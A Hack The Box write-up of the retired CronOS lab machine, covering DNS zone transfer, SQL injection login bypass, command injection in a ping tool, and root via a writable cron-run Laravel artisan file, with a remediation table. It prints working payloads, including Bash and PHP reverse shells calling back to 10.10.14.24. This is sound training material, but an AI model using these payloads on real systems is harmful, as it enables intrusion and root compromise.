# Hack The Box — CronOS

**Platform:** Hack The Box
**Difficulty:** Medium
**OS:** Linux
**Target IP:** 10.10.10.13
**Skills:** DNS zone transfer (AXFR) subdomain disclosure, SQL injection authentication bypass, OS command injection via a network-diagnostics form, cron-job privilege escalation via a world-writable Laravel entry point
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
CronOS hosts a Laravel-based site split across subdomains that aren't discoverable through normal brute-forcing — they're found instead through a misconfigured DNS zone transfer. The admin subdomain's login form is trivially bypassable with SQL injection, and the authenticated "ping"-style diagnostic tool behind it turns out to pass user input straight to a shell, giving command execution as `www-data`. As the box's name hints, privilege escalation comes from a root-run cron job that executes a Laravel entry-point file the web user can write to.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 22 | SSH |
| 53 | DNS |
| 80 | HTTP (Apache) |

Port 53 being open on an HTB target is a strong signal on its own — most boxes don't run an authoritative DNS server, so when one does, it's almost always because subdomains or zone data are meant to be part of the intended enumeration path.

### DNS enumeration
```
nslookup
> server 10.10.10.13
```
resolves the host's own hostname as `ns1.cronos.htb`, giving the base domain `cronos.htb` needed for the next step. Rather than brute-forcing subdomains blindly, a **zone transfer (AXFR)** is attempted directly against the authoritative server:

```bash
dig axfr cronos.htb @10.10.10.13
```

A zone transfer is meant to let a *secondary* DNS server pull a full copy of a zone's records from the primary — a legitimate, routine operation between trusted name servers. When the primary server will perform an AXFR for *any* client that asks, rather than restricting it to known secondaries, it hands over the server's complete internal record set to anyone, including subdomains never meant to be discoverable by brute-force. Here it leaks two additional records: `admin.cronos.htb` and `www.cronos.htb`.

Both are added to `/etc/hosts`. `cronos.htb` and `www.cronos.htb` both resolve to a default/out-of-scope Apache landing page with nothing of interest; `admin.cronos.htb`, however, presents a login form.

## Initial Access

**Technique 1: SQL injection authentication bypass**

Default/common credential guesses against the admin login fail, but a classic tautology-based SQL injection payload in the username field succeeds:
```
' or 1=1-- -
```
This works because the login query is almost certainly built by directly concatenating the submitted username into a `WHERE username = '...'` clause rather than using parameterized queries. Injecting `' or 1=1-- -` closes the intended string literal, appends a condition that's always true (`1=1`), and comments out whatever the rest of the original query was going to check (such as the password comparison) — so the query effectively becomes "return the first user row where true," authenticating as whichever account the application treats as the result, with no valid password ever supplied.

**Technique 2: OS command injection in a network-diagnostics tool**

Once authenticated, the admin panel exposes a form built around `ping` — the kind of "enter a host to test connectivity" utility that's a near-guaranteed command-injection candidate, since it almost always works by handing user input straight to a shell-executed system command rather than using a proper networking library. Testing confirms this directly: supplying a path instead of a host, combined with additional shell syntax, executes arbitrary commands and returns their output in the response:
```
command=ls -l&host=/var/www
```
```
command=whoami
```
Both the `command` and `host` parameters reach the shell, meaning there's no need to even chain off the ping syntax — commands can be submitted directly through the `command` field.

Intercepting the request in Burp Suite and sending it to Repeater makes it straightforward to swap in a URL-encoded Bash reverse shell as the `command` value:
```
command=bash+-c+'bash+-i+>%26+/dev/tcp/10.10.14.24/9001+0>%261'%26host=
```
```bash
nc -nlvp 9001
```
This returns an interactive shell as `www-data`.

User flag: `[REDACTED]`

## Privilege Escalation

**Technique: Cron-job privilege escalation via a world-writable Laravel `artisan` entry point**

Running `linpeas.sh` surfaces the box's namesake clue almost immediately — a crontab entry:
```
* * * * * root php /var/www/laravel/artisan schedule:run >> /dev/null 2>&1
```
`artisan` is Laravel's command-line entry point, normally used by developers to run framework commands (migrations, queued jobs, Laravel's own task scheduler). Running `artisan schedule:run` once a minute as root is a completely standard way to drive Laravel's internal task scheduler — the misconfiguration isn't in doing this, it's in the **file permissions**: checking `/var/www/laravel/artisan` as `www-data` shows it's writable by the web user. Since `artisan` is just a PHP script that gets executed wholesale by the cron job — not a compiled binary, not something cron treats specially — anything written into it runs with exactly the privilege the cron job runs as: root.

A PHP reverse-shell snippet is added to the top of the file, ahead of Laravel's own bootstrap code:
```php
$sock=fsockopen("10.10.14.24", 443);
exec("/bin/sh -i <&3 >&3 2>&3");
```
```bash
nc -nlvp 443
```
Within the next minute, cron invokes `php /var/www/laravel/artisan schedule:run` as root, PHP executes the injected code before ever reaching Laravel's normal logic, and the reverse shell connects back — running as root.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| DNS zone transfer (AXFR) allowed to any client | Authoritative server didn't restrict AXFR requests to known secondary name servers | Restrict zone transfers to explicitly trusted secondary DNS server IPs; disable AXFR entirely if no secondaries exist |
| SQL injection in admin login | Username input concatenated directly into a SQL query instead of using parameterized queries/prepared statements | Use parameterized queries/an ORM for all database access; never build SQL via string concatenation of user input |
| OS command injection in the ping/diagnostics tool | User-supplied host/command values passed directly to a shell-executed system call | Never invoke a shell with unsanitized user input; use language-level networking libraries instead of shelling out to `ping`, or at minimum strictly validate input against an allow-list (e.g. a valid IP/hostname regex) and use parameterized process execution (no shell interpolation) |
| World-writable cron-executed script | `artisan`, run every minute as root via cron, was writable by the low-privileged web user | Cron jobs running as root must only execute files owned and writable exclusively by root; the web server user should never have write access to anything root's crontab touches |

## Tools Used
- Nmap
- nslookup / dig (DNS zone transfer)
- Burp Suite
- Netcat
- LinPEAS
